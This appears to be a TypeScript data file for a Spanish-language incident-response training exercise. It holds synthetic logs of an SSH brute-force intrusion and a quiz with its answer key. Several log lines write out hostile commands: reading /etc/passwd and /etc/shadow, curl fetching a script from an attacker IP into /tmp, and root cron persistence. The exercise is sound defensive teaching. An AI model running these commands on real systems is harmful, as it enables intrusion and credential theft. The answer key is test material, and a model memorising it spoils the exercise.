// Incidente simulado de la Misión 4. Todos los datos son sintéticos.
// Las IP 203.0.113.0/24 y 198.51.100.0/24 están reservadas para documentación (RFC 5737).

export interface LogLine {
  ts: string;
  source: 'auth' | 'web' | 'sistema';
  host: string;
  text: string;
}

export const INCIDENT_LOGS: LogLine[] = [
  { ts: '2026-12-14 23:58:02', source: 'web', host: 'tiendalab', text: '10.0.0.15 - - "GET /productos HTTP/1.1" 200 5120 "Mozilla/5.0"' },
  { ts: '2026-12-15 00:02:11', source: 'auth', host: 'tiendalab', text: 'sshd[2201]: Accepted publickey for deploy from 10.0.0.5 port 50112 ssh2' },
  { ts: '2026-12-15 00:05:40', source: 'web', host: 'tiendalab', text: '198.51.100.23 - - "GET / HTTP/1.1" 200 4800 "Mozilla/5.0"' },
  { ts: '2026-12-15 02:10:01', source: 'auth', host: 'tiendalab', text: 'sshd[2390]: Failed password for root from 203.0.113.45 port 40011 ssh2' },
  { ts: '2026-12-15 02:10:03', source: 'auth', host: 'tiendalab', text: 'sshd[2390]: Failed password for root from 203.0.113.45 port 40013 ssh2' },
  { ts: '2026-12-15 02:10:06', source: 'auth', host: 'tiendalab', text: 'sshd[2391]: Failed password for admin from 203.0.113.45 port 40020 ssh2' },
  { ts: '2026-12-15 02:10:09', source: 'auth', host: 'tiendalab', text: 'sshd[2391]: Failed password for invalid user oracle from 203.0.113.45 port 40022 ssh2' },
  { ts: '2026-12-15 02:10:12', source: 'auth', host: 'tiendalab', text: 'sshd[2392]: Failed password for soporte from 203.0.113.45 port 40031 ssh2' },
  { ts: '2026-12-15 02:10:15', source: 'auth', host: 'tiendalab', text: 'sshd[2392]: Failed password for soporte from 203.0.113.45 port 40033 ssh2' },
  { ts: '2026-12-15 02:10:18', source: 'auth', host: 'tiendalab', text: 'sshd[2393]: Failed password for soporte from 203.0.113.45 port 40035 ssh2' },
  { ts: '2026-12-15 02:11:02', source: 'auth', host: 'tiendalab', text: 'sshd[2396]: Failed password for root from 198.51.100.77 port 61000 ssh2' },
  { ts: '2026-12-15 02:12:44', source: 'auth', host: 'tiendalab', text: 'sshd[2401]: Accepted password for soporte from 203.0.113.45 port 40107 ssh2' },
  { ts: '2026-12-15 02:12:44', source: 'auth', host: 'tiendalab', text: 'pam_unix(sshd:session): session opened for user soporte by (uid=0)' },
  { ts: '2026-12-15 02:13:30', source: 'sistema', host: 'tiendalab', text: 'bash_history[soporte]: id; uname -a; cat /etc/passwd' },
  { ts: '2026-12-15 02:14:05', source: 'auth', host: 'tiendalab', text: 'sudo: soporte : TTY=pts/1 ; PWD=/home/soporte ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow' },
  { ts: '2026-12-15 02:15:47', source: 'sistema', host: 'tiendalab', text: 'bash_history[soporte]: curl -o /tmp/.x http://203.0.113.45/x.sh; chmod +x /tmp/.x' },
  { ts: '2026-12-15 02:16:10', source: 'auth', host: 'tiendalab', text: 'sudo: soporte : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/crontab -e' },
  { ts: '2026-12-15 02:16:55', source: 'sistema', host: 'tiendalab', text: 'CRON[2440]: (root) CMD (/tmp/.x >/dev/null 2>&1) [entrada nueva en crontab de root]' },
  { ts: '2026-12-15 02:18:20', source: 'auth', host: 'tiendalab', text: 'sshd[2401]: Disconnected from user soporte 203.0.113.45 port 40107' },
  { ts: '2026-12-15 03:00:01', source: 'sistema', host: 'tiendalab', text: 'CRON[2502]: (root) CMD (/tmp/.x >/dev/null 2>&1)' },
  { ts: '2026-12-15 03:00:02', source: 'web', host: 'tiendalab', text: 'conexión saliente: tiendalab:51522 -> 203.0.113.45:4444 (proceso /tmp/.x, usuario root)' },
  { ts: '2026-12-15 08:30:12', source: 'web', host: 'tiendalab', text: "10.0.0.15 - - \"GET /buscar?q=zapatillas' HTTP/1.1\" 500 312 \"Mozilla/5.0\"" },
  { ts: '2026-12-15 08:31:00', source: 'auth', host: 'tiendalab', text: 'sshd[2601]: Accepted publickey for deploy from 10.0.0.5 port 50300 ssh2' },
];

export interface IncidentQuestion {
  id: string;
  prompt: string;
  type: 'text' | 'mcq' | 'multi';
  options?: string[];
  accept?: string[];
  answer?: number | number[];
  feedbackOk: string;
  feedbackBad: string;
}

export const INCIDENT_QUESTIONS: IncidentQuestion[] = [
  { id: 'ip', prompt: '¿Desde qué dirección IP se realizó el ataque que terminó en acceso?', type: 'text', accept: ['203.0.113.45'], feedbackOk: 'Correcto. 203.0.113.45 hizo intentos fallidos contra varias cuentas y luego logró acceder.', feedbackBad: 'Revisa qué IP aparece en los "Failed password" Y además en un "Accepted". 198.51.100.77 solo falló una vez: es ruido, no el atacante que entró.' },
  { id: 'cuenta', prompt: '¿Qué cuenta fue comprometida?', type: 'text', accept: ['soporte'], feedbackOk: 'Correcto: la cuenta soporte. Tras tres intentos fallidos, la contraseña correcta funcionó: probable contraseña débil o adivinada.', feedbackBad: 'Busca la línea "Accepted password" que viene desde la IP del atacante.' },
  { id: 'hora', prompt: '¿A qué hora (HH:MM:SS) fue el primer acceso exitoso del atacante?', type: 'text', accept: ['02:12:44', '2026-12-15 02:12:44'], feedbackOk: 'Correcto: 02:12:44. Este es el punto de partida de la cronología post-compromiso.', feedbackBad: 'Es la hora del "Accepted password" desde la IP atacante.' },
  { id: 'acciones', prompt: '¿Qué hizo el atacante después de entrar? Marca TODAS las acciones que muestran los registros.', type: 'multi', options: ['Reconocimiento del sistema (id, uname, /etc/passwd)', 'Leyó /etc/shadow usando sudo', 'Descargó un archivo ejecutable oculto en /tmp', 'Creó persistencia con una tarea programada (cron) como root', 'Borró la base de datos de la tienda', 'Estableció una conexión saliente hacia su IP (puerto 4444)'], answer: [0, 1, 2, 3, 5], feedbackOk: 'Exacto. Reconocimiento → robo de hashes → descarga de herramienta → persistencia → comunicación con su servidor. No hay evidencia de borrado de la base de datos: no hay que afirmar lo que los registros no muestran.', feedbackBad: 'Revisa línea por línea desde las 02:12:44. Marca solo lo que tiene evidencia directa en los registros.' },
  { id: 'falso', prompt: 'La petición de las 08:30:12 a /buscar con una comilla (respuesta 500) viene de 10.0.0.15. ¿Cómo la clasificas en ESTE incidente?', type: 'mcq', options: ['Es parte del ataque de 203.0.113.45', 'Es un evento distinto: merece revisión aparte (posible error de la aplicación o prueba interna), pero no pertenece a esta intrusión', 'Es irrelevante y se descarta sin más'], answer: 1, feedbackOk: 'Bien razonado. Viene de una IP interna, horas después y por otra vía. No se mezcla con el incidente, pero tampoco se ignora: un error 500 ante una comilla sugiere un posible problema de inyección que debe revisarse aparte.', feedbackBad: 'Correlacionar no es mezclarlo todo: compara origen, hora y técnica. Y "descartar sin más" pierde una señal que merece seguimiento.' },
  { id: 'contencion', prompt: '¿Qué medidas de contención y recuperación tomarías? Marca las apropiadas.', type: 'multi', options: ['Aislar el servidor de la red (manteniéndolo encendido para preservar evidencia en memoria)', 'Bloquear la IP 203.0.113.45 en el firewall', 'Deshabilitar la cuenta soporte y forzar cambio de credenciales', 'Eliminar la entrada maliciosa de cron y el archivo /tmp/.x tras preservar copias como evidencia', 'Considerar comprometidas las contraseñas de /etc/shadow y rotarlas', 'Apagar el servidor de inmediato y formatearlo sin documentar', 'Limitar el acceso SSH (claves en vez de contraseñas, bloqueo por intentos)'], answer: [0, 1, 2, 3, 4, 6], feedbackOk: 'Plan sólido: contener (aislar, bloquear, deshabilitar), preservar evidencia, erradicar (cron y binario), recuperar (rotar credenciales) y fortalecer (SSH con claves y bloqueo de intentos).', feedbackBad: 'Revisa: formatear sin documentar destruye evidencia y no explica cómo entraron; y faltan medidas como rotar todas las contraseñas expuestas.' },
];
